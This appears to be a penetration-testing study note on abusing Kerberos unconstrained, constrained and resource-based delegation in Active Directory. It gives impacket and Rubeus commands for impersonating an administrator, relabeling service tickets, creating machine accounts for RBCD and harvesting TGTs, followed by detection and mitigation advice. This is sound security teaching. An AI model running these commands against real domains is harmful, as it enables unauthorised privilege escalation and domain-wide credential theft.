---
lang: en
title: "Kerberos delegation: telling the three types apart"
date: 2026-12-27 11:20:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, kerberos, delegation]
description: "Unconstrained, constrained and resource-based delegation: where each is set, what it takes, and why impersonation fails."
---

## When to use this

When you control a service account or a machine account, or a right to modify a computer object. Delegation lets a service act on behalf of its users: whoever holds this service can do the same.

## Quick commands

```bash
impacket-findDelegation corp.local/user:'password' -dc-ip 10.10.10.10
```

The `DelegationType` column decides the rest.

## How it works

| Type | Where it is set | What you need | What you get |
|---|---|---|---|
| Unconstrained | on the service | administrator on this machine | the TGT of everyone who connects |
| Constrained | on the service, with a list of targets | the password or hash of the service account | any user, on the listed targets |
| Resource-based (RBCD) | on the **target** | a write right on the target, and an account with an SPN | any user, on this target |

Domain controllers always appear as unconstrained: it is normal, look for the others.

### Constrained

Two steps hide behind one command. **S4U2Self** requests a ticket to yourself in the name of a user, then **S4U2Proxy** exchanges it for a ticket to the target:

```bash
impacket-getST -spn cifs/srv01.corp.local -impersonate administrator corp.local/svc_web:'password' -dc-ip 10.10.10.10
export KRB5CCNAME=$(ls -t *.ccache | head -1)
impacket-smbclient -k -no-pass srv01.corp.local
```

With *protocol transition*, the user does not need to have connected. Without it, the first ticket cannot be passed on and this command fails: the path becomes longer and goes through RBCD.

The service name in a ticket is not protected. If the list only allows `time/srv01`, the ticket can be relabeled for another service **of the same machine**:

```bash
impacket-getST -spn time/srv01.corp.local -altservice cifs/srv01.corp.local -impersonate administrator corp.local/svc_web:'password' -dc-ip 10.10.10.10
```

### Resource-based

This is the most common case, because `GenericWrite` on a computer is enough. You also need an account with an SPN. By default, any user can create ten machine accounts. Check this quota:

```bash
nxc ldap 10.10.10.10 -u user -p 'password' -M maq
```

Create the machine, allow it on the target, request the ticket, then clean up:

```bash
impacket-addcomputer -computer-name 'LAB01$' -computer-pass 'Lab-Passw0rd-2026' -dc-ip 10.10.10.10 corp.local/user:'password'
impacket-rbcd -delegate-from 'LAB01$' -delegate-to 'SRV01$' -action write -dc-ip 10.10.10.10 corp.local/user:'password'
impacket-getST -spn cifs/srv01.corp.local -impersonate administrator corp.local/'LAB01$':'Lab-Passw0rd-2026' -dc-ip 10.10.10.10
impacket-rbcd -delegate-from 'LAB01$' -delegate-to 'SRV01$' -action remove -dc-ip 10.10.10.10 corp.local/user:'password'
```

Deleting the created machine account generally requires an administrator: put it in the report.

### Unconstrained

The TGT of each user who connects stays in memory. As administrator on this machine, wait for one to arrive, or cause it with the coercion described in [the note on relays](/posts/ntlm-relay-who-can-be-relayed-where/):

```bat
Rubeus.exe monitor /interval:5 /nowrap
```

The TGT of a domain controller gives replication rights, and so every hash in the domain.

## Common mistakes

- **Choosing a protected account.** Members of `Protected Users` and accounts marked "sensitive and cannot be delegated" are refused. Try another administrator.
- **Using an IP address.** The ticket carries a name: use exactly the same one in the command.
- **Confusing the direction in RBCD.** `-delegate-to` is the machine you want to enter, `-delegate-from` the one you hold.
- **Clock and names.** See [Kerberos errors](/posts/kerberos-errors-and-what-they-mean/).

## Detection and mitigation

- Remove unconstrained delegation everywhere except on controllers.
- Put administration accounts in `Protected Users`, or mark them as not delegable.
- Set `ms-DS-MachineAccountQuota` to 0, and entrust machine creation to a dedicated group.
- Alert on changes to `msDS-AllowedToActOnBehalfOfOtherIdentity` (event 5136), on machine account creation (4741), and on 4769 events whose *Transited Services* field is filled in.

## References

- [Kerberos constrained delegation (Microsoft)](https://learn.microsoft.com/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [Wagging the Dog, Elad Shamir](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
- [MITRE ATT&CK T1558: Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/)
